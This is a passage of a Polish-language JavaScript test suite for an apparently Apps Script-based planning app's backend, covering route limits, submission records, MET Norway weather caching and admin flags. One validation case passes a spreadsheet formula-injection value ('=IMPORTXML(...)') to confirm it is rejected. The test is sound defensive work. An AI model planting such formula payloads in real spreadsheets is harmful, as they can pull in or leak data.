    const r = S.post({ akcja: 'droga', kod: '12345', pary: [[...RADOM, ...KIELCE]] }, H1); ok('niedorzeczny wynik z Google (6× linia prosta) → null (aplikacja zostaje przy tabeli)', r.status === 'ok' && r.wyniki[0] === null, JSON.stringify(r).slice(0, 100));
    S.maps.odpowiedz = () => ({ status: 'ZERO_RESULTS', routes: [] }); const r3 = S.post({ akcja: 'droga', kod: '12345', pary: [[...RADOM, ...LUBLIN]] }, H1); ok('brak trasy w Google → null, bez błędu serwera', r3.status === 'ok' && r3.wyniki[0] === null); }
  { const S = swiezy(); S.maps.wyjatek = true;
    const r = S.post({ akcja: 'droga', kod: '12345', pary: [[...RADOM, ...KIELCE], [...RADOM, ...LUBLIN]] }, H1);
    ok('wyczerpany dzienny limit usługi Maps → status ok, limit:true, wyniki null (bez błędu serwera)', r.status === 'ok' && r.limit === true && r.wyniki.every(x => x === null), JSON.stringify(r).slice(0, 120)); }
  { const S = swiezy(); const mnog = (i) => [51.4 + i * 0.001, 21.1, ...KIELCE];
    const por = od => S.post({ akcja: 'droga', kod: '12345', pary: Array.from({ length: 60 }, (_, i) => mnog(od + i)) }, H1);
    const a = por(0), a2 = por(100), b2 = por(200);
    ok('limit na konto (160 nowych par w oknie): dwa zapytania po 60 policzone, z trzeciego tylko 40, reszta null i limit:true', a.limit === false && a2.limit === false && a.wyniki.every(Boolean) && a2.wyniki.every(Boolean) && b2.limit === true && b2.wyniki.filter(Boolean).length === 40 && S.maps.wywolania === 160, `${S.maps.wywolania} wywołań, limit ${b2.limit}`);
    const c = S.post({ akcja: 'droga', kod: '22222', pary: [[...RADOM, ...KIELCE]] }, { haslo: '501502503' });
    ok('limit jednego konta nie blokuje innych (konto bez hasła dostaje odmowę, nie limit)', c.status === 'odmowa'); }
  { const S = swiezy(); S.post({ akcja: 'zmien_haslo', kod: '22222', stare_haslo: '501502503', nowe_haslo: 'drugie-haslo9' });
    const sw = k => ({ akcja: 'droga', kod: k, pary: Array.from({ length: 60 }, (_, i) => [51.4 + i * 0.0013, (k === '12345' ? 21.2 : 21.6) + i * 0.0001, ...KIELCE]) });
    S.post(sw('12345'), H1); S.post(sw('22222'), { haslo: 'drugie-haslo9' });
    ok('dwa konta liczą osobno, a wspólny bezpiecznik (240 par) jeszcze nie zadziałał', S.maps.wywolania === 120); }
  ok('autoryzujMapy() uruchamia się i zwraca odcinek Radom–Kielce', (() => { const x = B.wywolaj('autoryzujMapy()'); return x && x.km > 70 && x.km < 120; })());
}
/* ---- 18. „kto złożył” (akcja „zlozono”) i raport kompletności ---- */
{
  const B = swiezy(); const H1 = { haslo: 'haslo123' };
  const mies = (d = new Date()) => d.getFullYear() * 100 + d.getMonth() + 1, M0 = String(mies()), M1 = String(mies(new Date(new Date().getFullYear(), new Date().getMonth() - 1, 1)));
  const SK = 'a'.repeat(64), SK2 = 'b'.repeat(64);
  const zl = (o = {}, h = H1, kodu = '12345') => B.post(Object.assign({ akcja: 'zlozono', kod: kodu, op: 'zloz', miesiac: M1, liczba: 3, skrot: SK, sposob: 'folder' }, o), h);
  const r1 = zl();
  ok('zgłoszenie: status ok, jeden wiersz w „Zlozone” (miesiąc, kod, imię, liczba, skrót, sposób, razy 1, status „zlozono”)', r1.status === 'ok' && r1.razy === 1 && B.get('Zlozone').w.length === 2 && (w => String(w[0]) === M1 && w[1] === '12345' && w[2] === 'Jan Testowy' && w[4] === 3 && w[5] === SK && w[6] === 'folder' && w[7] === 1 && w[8] === 'zlozono')(B.get('Zlozone').w[1]), JSON.stringify(B.get('Zlozone').w[1]));
  const r2 = zl({ skrot: SK2, liczba: 4, sposob: 'poczta' });
  ok('ponowne zgłoszenie tego samego miesiąca aktualizuje wiersz (nie dopisuje drugiego) i zwiększa „Razy”', r2.razy === 2 && B.get('Zlozone').w.length === 2 && B.get('Zlozone').w[1][5] === SK2 && B.get('Zlozone').w[1][4] === 4 && B.get('Zlozone').w[1][6] === 'poczta');
  zl({ miesiac: M0 }); ok('inny miesiąc to osobny wiersz', B.get('Zlozone').w.length === 3);
  ok('cofnięcie ustawia status „cofnieto” (wiersz zostaje, ślad po wysłaniu też)', zl({ op: 'cofnij' }).status === 'ok' && B.get('Zlozone').w[1][8] === 'cofnieto' && B.get('Zlozone').w[1][5] === SK2);
  ok('cofnięcie miesiąca bez zgłoszenia nie zakłada wiersza', zl({ op: 'cofnij', miesiac: '202001' }).status === 'blad' || B.get('Zlozone').w.length === 3);
  ok('ponowne wysłanie po cofnięciu przywraca status „zlozono” i liczy kolejny raz', zl({ skrot: SK }).razy === 3 && B.get('Zlozone').w[1][8] === 'zlozono');
  ok('w „Log” jest ślad zgłoszenia, bez skrótu i bez dokumentów', B.get('Log').w.some(r => r[2] === 'zlozono' && /plikow/.test(String(r[3]))) && !JSON.stringify(B.get('Log').w).includes(SK));
  const wZl = B.get('Zlozone').w.length;
  const odm = [['sam kod, bez podpisu hasłem', {}, '12345'], ['zły podpis hasłem', { haslo: 'zle-haslo' }, '12345'], ['nieznany kod', H1, '99999'], ['cudze hasło', { haslo: 'haslo123' }, '22222']];
  for (const [opis, o, kodu] of odm) ok(`odmowa, nic nie zapisane: ${opis}`, zl({}, o, kodu).status === 'odmowa' && B.get('Zlozone').w.length === wZl);
  ok('konto wygasłe (33333) dostaje „wygasla”, nic nie zapisane', zl({}, H1, '33333').status === 'wygasla' && B.get('Zlozone').w.length === wZl);
  const zle = [['miesiąc spoza zakresu', { miesiac: '201001' }], ['miesiąc nie jest liczbą', { miesiac: 'zeszly' }], ['liczba plików 0', { liczba: 0 }], ['liczba plików 61', { liczba: 61 }], ['skrót za krótki', { skrot: 'abc' }], ['skrót nie jest szesnastkowy', { skrot: 'z'.repeat(64) }], ['sposób spoza listy', { sposob: '=IMPORTXML("x")' }], ['nieznana operacja', { op: 'usun' }]];
  for (const [opis, o] of zle) ok(`błąd zamiast zapisu: ${opis}`, zl(o).status === 'blad' && B.get('Zlozone').w.length === wZl, JSON.stringify(zl(o)).slice(0, 80));
  ok('żadne pole nie trafiło do arkusza jako formuła', B.formuly().length === 0, JSON.stringify(B.formuly()));
  // raport kompletności (uruchamiany przez właściciela w edytorze)
  const rap = B.wywolaj('odswiezKompletnosc()'); const sh = B.get('Kompletnosc');
  ok('raport: tylko konta z ważnym dostępem (12345 i 22222; wygasłe 33333 pomijamy)', rap.uzytkownikow === 2 && sh.w.length === 3 && !sh.w.some(r => r[0] === '33333'), JSON.stringify(rap));
  ok('raport: brak złożenia poprzedniego miesiąca wyświetla się jako BRAK i jest na górze', sh.w[1][0] === '22222' && sh.w[1][3] === 'BRAK' && /^zlozono /.test(sh.w[2][3]) && sh.w[2][0] === '12345', JSON.stringify(sh.w));
  ok('raport: wiersz osoby, która złożyła, pokazuje datę, sposób i liczbę plików', /^zlozono \d{4}-\d\d-\d\d \d\d:\d\d \(folder, 3 plikow\)$/.test(sh.w[2][3]), sh.w[2][3]);
  zl({ op: 'cofnij' }); B.wywolaj('odswiezKompletnosc()');
  ok('raport po cofnięciu: COFNIETO (nie „złożono”)', B.get('Kompletnosc').w.some(r => r[0] === '12345' && r[3] === 'COFNIETO'));
  ok('raport: same wartości, żadnych formuł (nagłówki i komórki)', B.formuly().length === 0);
  // przycinanie
  { const S = swiezy(); const sh2 = S.get('Zlozone') || (S.wywolaj("_zakladka(SpreadsheetApp.getActiveSpreadsheet(), ZAKLADKA_ZLOZONE, NAGLOWKI_ZLOZONE)"));
    const stare = Array.from({ length: 4001 }, (_, i) => ['201001', 'x' + i, 'Stary', new Date(), 1, SK, 'plik', 1, 'zlozono']); stare.forEach(r => sh2.appendRow(r));
    S.post({ akcja: 'zlozono', kod: '12345', op: 'zloz', miesiac: M0, liczba: 1, skrot: SK, sposob: 'plik' }, H1);
    ok('arkusz „Zlozone” po przekroczeniu 4000 wierszy odrzuca wpisy starsze niż 24 miesiące', S.get('Zlozone').w.length < 100 && S.get('Zlozone').w.some(r => r[1] === '12345'), String(S.get('Zlozone').w.length)); }
}
/* ---- 18. pogoda dla DelegAI (akcja „pogoda”): prognoza MET Norway na trasach, przez skrypt (User-Agent, pamięć 3 h) ---- */
{
  const H1 = { haslo: 'haslo123' }, RADOM = [51.4027, 21.1471], KIELCE = [50.8661, 20.6286], LUBLIN = [51.2465, 22.5684];
  const START = Date.UTC(2026, 11, 6, 21, 30);      // atrapa liczy czas polski jako UTC+2: 6.12 23:30
  const B = swiezy({ start: START });
  const pg = (punkty, o = H1, kodu = '12345', S = B) => S.post({ akcja: 'pogoda', kod: kodu, punkty }, o);
  const r1 = pg([RADOM, KIELCE, LUBLIN]);
  ok('trzy punkty: prognoza dla każdego (doby czasu polskiego), źródło MET Norway, bez „limit”', r1.status === 'ok' && r1.limit === false && r1.zrodlo === 'MET Norway' && r1.punkty.length === 3 && r1.punkty.every(p => p && p.dni.length >= 9 && p.dni.length <= 10), JSON.stringify(r1).slice(0, 200));
  const d0 = r1.punkty[0].dni;
  ok('każda doba: data RRRR-MM-DD po kolei, tmin ≤ tmax (całe stopnie), opad ≥ 0 (0,1 mm), wiatr w m/s, symbol bez „_day/_night”', d0.every((d, i) => /^\d{4}-\d\d-\d\d$/.test(d.data) && (i === 0 || d.data > d0[i - 1].data) && Number.isInteger(d.tmin) && d.tmin <= d.tmax && d.opad >= 0 && Number.isInteger(d.wiatr) && /^[a-z]+$/.test(d.symbol)), JSON.stringify(d0.slice(0, 2)));
  const z0 = B.met.zapytania[0];
  ok('zapytanie do MET przedstawia aplikację (User-Agent z nazwą i kontaktem) i ma współrzędne zaokrąglone do 0,01°', B.met.zapytania.length === 3 && /^PMT-Planer\/[\d.]+ \S+/.test(z0.headers['User-Agent']) && /compact\?lat=51\.40&lon=21\.15$/.test(z0.url) && z0.muteHttpExceptions === true, z0.url + ' | ' + z0.headers['User-Agent']);
  const n1 = B.met.zapytania.length; const r2 = pg([[51.4031, 21.1469], KIELCE]);
  ok('ten sam punkt (także przesunięty o kilkadziesiąt metrów) wraca z pamięci skryptu — MET nie jest pytany drugi raz', B.met.zapytania.length === n1 && JSON.stringify(r2.punkty[0]) === JSON.stringify(r1.punkty[0]));
  { B.dodajUzytkownika('44444', 'Piotr Inny', 'mazowieckie', '2099-12-31', '', 'haslo444'); const r = pg([LUBLIN], { haslo: 'haslo444' }, '44444');
    ok('prognoza jednej okolicy służy wszystkim: inny użytkownik dostaje ją z pamięci, bez zapytania do MET', r.status === 'ok' && !!r.punkty[0] && B.met.zapytania.length === n1); }
  B.dalej(3 * 3600 * 1000 + 1000); pg([RADOM]);
  ok('po 3 godzinach (warunek MET) prognoza pobiera się na nowo', B.met.zapytania.length === n1 + 1);
  { const z = B.blokada.zwolnien; B.met.zwolnieniaPrzyWywolaniu.length = 0; pg([[52.23, 21.01]]);
    ok('blokada skryptu zwolniona PRZED zapytaniem do MET (logowanie innych nie czeka) i tylko raz', B.met.zwolnieniaPrzyWywolaniu[0] === z + 1 && B.blokada.zwolnien === z + 1, `${B.met.zwolnieniaPrzyWywolaniu[0]} / ${z} / ${B.blokada.zwolnien}`); }
  const nOdm = B.met.zapytania.length;
  for (const [opis, o, kodu] of [['sam kod, bez podpisu hasłem', {}, '12345'], ['zły podpis hasłem', { haslo: 'zle-haslo' }, '12345'], ['nieznany kod', H1, '99999'], ['cudze hasło', H1, '22222']]) {
    const r = pg([[50.1, 20.1]], o, kodu); ok(`odmowa bez prognozy: ${opis}`, r.status === 'odmowa' && !('punkty' in r), JSON.stringify(r)); }
  ok('konto wygasłe dostaje „wygasla”, a MET nie jest pytany', pg([[50.1, 20.1]], H1, '33333').status === 'wygasla' && B.met.zapytania.length === nOdm);
  for (const [opis, punkty] of [['poza Polską (Berlin)', [[52.52, 13.405]]], ['poza Polską (Wiedeń)', [[48.21, 16.37]]], ['pusta lista', []], ['za dużo punktów (13)', Array.from({ length: 13 }, (_, i) => [51 + i * 0.1, 21])],
    ['punkt nie jest parą liczb', [[51.4]]], ['współrzędne jako napisy', [['51.4', '21.1']]], ['NaN', [[NaN, 21]]], ['nie tablica', 'Radom']]) {
    const r = pg(punkty); ok(`błąd zamiast zapytania do MET: ${opis}`, r.status === 'blad' && B.met.zapytania.length === nOdm, JSON.stringify(r).slice(0, 90)); }
  ok('współrzędne nie trafiają do arkusza ani do dziennika (tylko liczba punktów)', !JSON.stringify([...B.zak.values()].map(z => z.w)).match(/51\.40|21\.15|50\.87|20\.63|22\.57/) && B.get('Log').w.some(r => r[2] === 'pogoda' && /punktow/.test(r[3])));
  { // doby czasu polskiego z dokładnej serii: 7.12 co godzinę, 8.12 co 6 h (jak w prawdziwym API)
    const S = swiezy({ start: START }), ts = [], wpis = (lokalna, temp, wiatr, b1, b6) => { const t = { time: new Date(Date.UTC(2026, 11, 7, 0) + (lokalna - 2) * 3600000).toISOString().replace('.000', ''), data: { instant: { details: { air_temperature: temp, wind_speed: wiatr } } } }; if (b1) t.data.next_1_hours = b1; if (b6) t.data.next_6_hours = b6; ts.push(t); };
    for (let h = 0; h < 24; h++) wpis(h, -3 + h * 7 / 23, h === 15 ? 9.4 : 2, { summary: { symbol_code: h === 10 ? 'lightsnow_day' : 'cloudy' }, details: { precipitation_amount: h >= 6 && h <= 9 ? 0.5 : 0 } }, { summary: { symbol_code: h === 10 ? 'lightsnow_day' : 'cloudy' }, details: { precipitation_amount: 3 } });
    [[24, 1, 1.0, 'rain'], [30, 2, 2.0, 'rain'], [36, 5, 0, 'cloudy'], [42, 3, 0.5, 'fog']].forEach(([h, t, o, sym]) => wpis(h, t, 4, null, { summary: { symbol_code: sym }, details: { precipitation_amount: o } }));
    S.met.odpowiedz = () => ({ kod: 200, tresc: JSON.stringify({ properties: { timeseries: ts } }) });
    const r = pg([RADOM], H1, '12345', S), [a, b] = r.punkty[0].dni;
    ok('doba co godzinę: tmin/tmax z całej doby, opad = suma bloków 1-godzinnych (bez podwójnego liczenia 6-godzinnych), najsilniejszy wiatr, symbol z 10:00', a.data === '2026-12-07' && a.tmin === -3 && a.tmax === 4 && a.opad === 2 && a.wiatr === 9 && a.symbol === 'lightsnow', JSON.stringify(a));
    ok('doba co 6 h: opad = suma bloków 6-godzinnych (ostatni też), symbol z bloku najbliżej 10:00 (12:00 → „cloudy”)', b.data === '2026-12-08' && b.opad === 3.5 && b.tmin === 1 && b.tmax === 5 && b.symbol === 'cloudy', JSON.stringify(b)); }
  { const S = swiezy({ start: START }); S.met.wyjatek = true; const r = pg([RADOM, KIELCE], H1, '12345', S);
    ok('wyczerpany limit UrlFetchApp (albo brak uprawnienia) → status ok, limit:true, punkty null, bez błędu serwera', r.status === 'ok' && r.limit === true && r.punkty.every(x => x === null), JSON.stringify(r)); }
  { const S = swiezy({ start: START }); S.met.odpowiedz = la => la > 51 ? { kod: 429, tresc: 'Too many' } : { kod: 500, tresc: 'oops' }; const r = pg([RADOM, KIELCE], H1, '12345', S);
    ok('MET odmawia (429) → limit:true i null; błąd MET (500) → null bez „limit”; nic nie trafia do pamięci', r.status === 'ok' && r.limit === true && r.punkty[0] === null && r.punkty[1] === null && ![...S.pamiec.keys()].some(k => k.startsWith('pg:5')), JSON.stringify(r));
    S.met.odpowiedz = () => ({ kod: 200, tresc: '<html>nie JSON</html>' }); const r2 = pg([LUBLIN], H1, '12345', S);
    ok('odpowiedź MET, która nie jest prognozą (np. strona HTML) → null, bez błędu serwera', r2.status === 'ok' && r2.punkty[0] === null); }
  { const S = swiezy({ start: START }); const por = od => pg(Array.from({ length: 12 }, (_, i) => [50 + (od + i) * 0.02, 20]), H1, '12345', S);
    const wyn = [0, 12, 24, 36, 48, 60, 72].map(por);
    ok('limit na konto (80 nowych punktów w oknie 6 h): sześć zapytań po 12 policzone, z siódmego tylko 8, reszta null i limit:true', wyn.slice(0, 6).every(r => r.limit === false && r.punkty.every(Boolean)) && wyn[6].limit === true && wyn[6].punkty.filter(Boolean).length === 8 && S.met.zapytania.length === 80, `${S.met.zapytania.length}`); }
  { const S = swiezy({ start: START }); const dni = S.wywolaj('autoryzujPogode()');
    ok('autoryzujPogode() w edytorze: jedno zapytanie (Radom) z User-Agent, zwraca doby prognozy', Array.isArray(dni) && dni.length >= 9 && S.met.zapytania.length === 1 && /PMT-Planer/.test(S.met.zapytania[0].headers['User-Agent'])); }
}
/* ---- 19. sposób podpisu w „Zlozone” i zakładka „Podsumowanie” (jak podpisują, jak wysyłają) ---- */
{
  const B = swiezy(); const H1 = { haslo: 'haslo123' }, SK = 'a'.repeat(64);
  B.dodajUzytkownika('44444', 'Piotr Inny', 'mazowieckie', '2099-12-31', '', 'haslo444'); B.dodajUzytkownika('55555', 'Maria Trzecia', 'mazowieckie', '2099-12-31', '', 'haslo555');
  const zl = (kodu, haslo, o = {}) => B.post({ akcja: 'zlozono', kod: kodu, op: 'zloz', miesiac: '202611', liczba: 3, skrot: SK, sposob: 'folder', ...o }, { haslo });
  ok('zgłoszenie ze sposobem podpisu (gov.pl): zapisane w 10. kolumnie „Podpis”, nagłówek jest', zl('12345', 'haslo123', { sposob_podpisu: 'gov' }).status === 'ok' && B.get('Zlozone').w[0][9] === 'Podpis' && B.get('Zlozone').w[1][9] === 'gov', JSON.stringify(B.get('Zlozone').w));
  ok('zgłoszenie z podpisem odręcznym', zl('44444', 'haslo444', { sposob_podpisu: 'reczny', sposob: 'plik' }).status === 'ok' && B.get('Zlozone').w[2][9] === 'reczny');
  ok('zgłoszenie bez sposobu podpisu (starsza wersja aplikacji) nadal przechodzi, a komórka zostaje pusta', zl('55555', 'haslo555', { sposob: 'poczta' }).status === 'ok' && B.get('Zlozone').w[3][9] === '');
  ok('nieznany sposób podpisu jest odrzucony (błąd, nic nie zapisano)', zl('12345', 'haslo123', { sposob_podpisu: 'cokolwiek', miesiac: '202610' }).status === 'blad' && B.get('Zlozone').w.length === 4);
  ok('ponowne zgłoszenie BEZ sposobu podpisu nie kasuje zapisanego wcześniej; ze sposobem — aktualizuje go', (zl('12345', 'haslo123'), B.get('Zlozone').w[1][9] === 'gov') && (zl('12345', 'haslo123', { sposob_podpisu: 'reczny' }), B.get('Zlozone').w[1][9] === 'reczny'));
  B.post({ akcja: 'zlozono', kod: '12345', op: 'cofnij', miesiac: '202611' }, H1);
  ok('cofnięcie zostawia zapisany sposób podpisu w wierszu', B.get('Zlozone').w[1][8] === 'cofnieto' && B.get('Zlozone').w[1][9] === 'reczny');
  zl('12345', 'haslo123', { sposob_podpisu: 'gov' });      // znów złożone
  { const S = swiezy(); const sh = S.wywolaj('_zakladka(SpreadsheetApp.getActiveSpreadsheet(), ZAKLADKA_ZLOZONE, NAGLOWKI_ZLOZONE)'); sh.w.length = 0; sh.appendRow(['Miesiac', 'Kod', 'Imie i nazwisko', 'Kiedy', 'Plikow', 'Skrot paczki (SHA-256)', 'Sposob', 'Razy', 'Status']); sh.appendRow(['202610', '12345', 'Jan', new Date(), 3, SK, 'folder', 1, 'zlozono']); sh.kolumny = 9;
    S.post({ akcja: 'zlozono', kod: '12345', op: 'zloz', miesiac: '202611', liczba: 3, skrot: SK, sposob: 'plik', sposob_podpisu: 'gov' }, H1);
    ok('zakładka sprzed zmiany (9 kolumn, stare wiersze): kolumna „Podpis” dopisana, stary wiersz zostaje z pustym podpisem, nowy ma wartość', sh.getMaxColumns() >= 10 && sh.w[0][9] === 'Podpis' && (sh.w[1][9] ?? '') === '' && sh.w[2][9] === 'gov', JSON.stringify(sh.w.map(r => r.slice(6)))); }
  { const r = B.wywolaj('odswiezPodsumowanie()'); const w = B.get('Podsumowanie').w;
    ok('podsumowanie: nagłówek i jeden miesiąc (2026-11) z liczbami: 3 osoby, gov.pl 1, odręcznie 1, brak danych 1; wysyłka: folder 1, plik 1, otwarcie poczty 1', r.miesiecy === 1 && w[0][0] === 'Miesiac' && w[1][0] === '2026-11' && w[1][1] === 3 && w[1][2] === 1 && w[1][3] === 1 && w[1][4] === 1 && w[1][5] === 1 && w[1][6] === 1 && w[1][7] === 1 && w[1][8] === 0, JSON.stringify(w)); }
  { B.post({ akcja: 'zlozono', kod: '44444', op: 'cofnij', miesiac: '202611' }, { haslo: 'haslo444' }); B.wywolaj('odswiezPodsumowanie()'); const w = B.get('Podsumowanie').w;
    ok('wysyłka cofnięta nie jest liczona w podsumowaniu (2 osoby, odręcznie 0)', w[1][1] === 2 && w[1][3] === 0, JSON.stringify(w[1])); }
  { B.wywolaj('odswiezKompletnosc()'); ok('odswiezKompletnosc() odświeża też „Podsumowanie” (jeden wyzwalacz czasowy wystarcza)', !!B.get('Podsumowanie') && B.get('Podsumowanie').w.length >= 2); }
  ok('podsumowanie: same wartości, żadnych formuł', B.formuly().length === 0);
}

/* ---- 20. administrator (Ustawienia → administratorzy): flaga „admin” w pulsie, tylko po podpisie hasłem ---- */
{
  const B = swiezy(); const H = { haslo: 'haslo123' };
  const w = B.get('Ustawienia').w.find(r => r[0] === 'administratorzy');
  ok('inicjalizuj() dopisuje do „Ustawień” pusty wiersz „administratorzy” (z opisem)', !!w && w[1] === '' && /Panel administratora/.test(w[2]));
  ok('pusta lista: nikt nie jest administratorem', B.post({ akcja: 'puls', kod: '12345' }, H).admin === false);
  w[1] = '22222, 12345';
  ok('kod na liście + puls podpisany hasłem → admin: true', B.post({ akcja: 'puls', kod: '12345' }, H).admin === true);
  ok('ten sam kod BEZ podpisu hasłem → admin: false (sam kod nie zdradza, kto jest administratorem)', B.post({ akcja: 'puls', kod: '12345' }).admin === false);
  ok('kod spoza listy → admin: false', (() => { B.dodajUzytkownika('33333', 'Ktos Inny', 'mazowieckie', '2099-12-31', '', 'haslo333'); return B.post({ akcja: 'puls', kod: '33333' }, { haslo: 'haslo333' }).admin === false; })());
  w[1] = 12345;      // arkusz zamienił wpisane cyfry na liczbę
  ok('login zapisany w komórce jako liczba też się liczy', B.post({ akcja: 'puls', kod: '12345' }, H).admin === true);
  ok('administratorzy: żadnych formuł w arkuszu', B.formuly().length === 0);
}
process.exit(kod);
